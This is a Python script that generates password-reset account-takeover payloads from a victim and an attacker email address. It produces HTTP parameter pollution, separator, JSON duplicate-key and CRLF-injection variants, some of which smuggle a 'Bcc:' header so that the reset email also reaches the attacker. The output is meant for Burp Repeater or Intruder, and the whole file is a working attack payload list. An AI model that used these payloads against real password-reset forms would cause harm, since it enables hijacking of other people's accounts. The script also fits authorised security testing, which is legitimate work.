#!/usr/bin/env python3
"""
Password-reset email-parameter variant generator.

Generates the text of common HPP / separator / CRLF-injection variants
for a given pair of emails, so you can manually paste them into Burp
Repeater or build an Intruder payload list. This script does NOT send
any requests — it only prints strings.

Usage:
    python3 gen_email_variants.py victim@test.com attacker@test.com
    python3 gen_email_variants.py victim@test.com attacker@test.com -o payloads.txt
"""

import argparse


def build_variants(victim: str, attacker: str):
    v, a = victim, attacker
    variants = {
        "HPP - double param (&)": f"email={v}&email={a}",
        "HPP - double param (encoded &)": f"email={v}%26email={a}",
        "HPP - double param (;)": f"email={v};email={a}",
        "HPP - array syntax": f"email[]={v}&email[]={a}",
        "Separator - comma": f"email={v},{a}",
        "Separator - space (encoded)": f"email={v}%20{a}",
        "Separator - pipe": f"email={v}|{a}",
        "CRLF - %0d%0a Bcc": f"email={v}%0d%0aBcc:{a}",
        "CRLF - %0a Bcc": f"email={v}%0aBcc:{a}",
        "CRLF - %0d Bcc": f"email={v}%0dBcc:{a}",
        "CRLF - literal \\r\\n Bcc": f"email={v}\\r\\nBcc:{a}",
        "CRLF - literal \\r Bcc": f"email={v}\\rBcc:{a}",
        "CRLF - literal \\n Bcc": f"email={v}\\nBcc:{a}",
        "JSON - duplicate key": '{"email":"%s","email":"%s"}' % (v, a),
        "JSON - array value": '{"email":["%s","%s"]}' % (v, a),
        "No domain (victim only, local part)": f"email={v.split('@')[0]}",
        "No TLD (victim only)": f"email={v.split('@')[0]}@{v.split('@')[1].split('.')[0]}",
    }
    return variants


def main():
    parser = argparse.ArgumentParser(description="Generate password-reset email parameter variants (output only, no requests sent).")
    parser.add_argument("victim_email", help="The 'real' / target email")
    parser.add_argument("attacker_email", help="Your second test account's email")
    parser.add_argument("-o", "--output", help="Optional file to write the list to (plain text, one per line, for Intruder payload import)")
    args = parser.parse_args()

    variants = build_variants(args.victim_email, args.attacker_email)

    lines = []
    for label, payload in variants.items():
        lines.append(f"# {label}\n{payload}\n")

    output_text = "\n".join(lines)
    print(output_text)

    if args.output:
        with open(args.output, "w") as f:
            for payload in variants.values():
                f.write(payload + "\n")
        print(f"\n[+] Raw payload list (for Intruder) written to: {args.output}")


if __name__ == "__main__":
    main()